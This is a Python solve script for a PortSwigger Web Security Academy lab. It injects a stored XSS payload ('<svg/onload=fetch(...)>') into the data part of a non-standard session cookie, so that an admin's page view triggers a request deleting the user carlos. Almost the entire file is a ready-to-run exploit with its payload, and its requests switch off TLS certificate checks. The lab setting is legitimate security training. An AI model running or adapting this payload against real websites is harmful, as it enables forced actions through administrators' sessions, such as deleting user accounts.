#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Scanning non-standard data structures.

The session cookie has a non-standard structure: <data>:<token>.
The data portion is stored server-side and reflected without sanitisation.
We inject an XSS payload into the data field to delete carlos when the admin views the page.
"""

import argparse
import urllib.parse
import requests


def build_cookie(payload: str, token: str) -> str:
    encoded = urllib.parse.quote(payload, safe="")
    return f"{encoded}%3a{token}"


def exploit(lab_host: str, session_token: str) -> None:
    xss = "<svg/onload=fetch('/admin/delete?username=carlos')>"
    cookie_value = build_cookie(xss, session_token)

    url = f"https://{lab_host}/my-account?id=wiener"
    headers = {
        "Cookie": f"session={cookie_value}",
        "User-Agent": "Mozilla/5.0",
    }

    print(f"[*] Sending malicious cookie to store XSS payload...")
    print(f"[*] Cookie: session={cookie_value}")

    resp = requests.get(url, headers=headers, verify=False)
    print(f"[*] Response: {resp.status_code}")
    print("[+] Payload stored. Wait for admin bot to visit — carlos will be deleted.")


def main():
    parser = argparse.ArgumentParser(
        description="Stored XSS via non-standard session cookie structure"
    )
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    parser.add_argument("session_token", help="Real session token (part after ':' in the cookie)")
    args = parser.parse_args()

    exploit(args.lab_host, args.session_token)


if __name__ == "__main__":
    main()
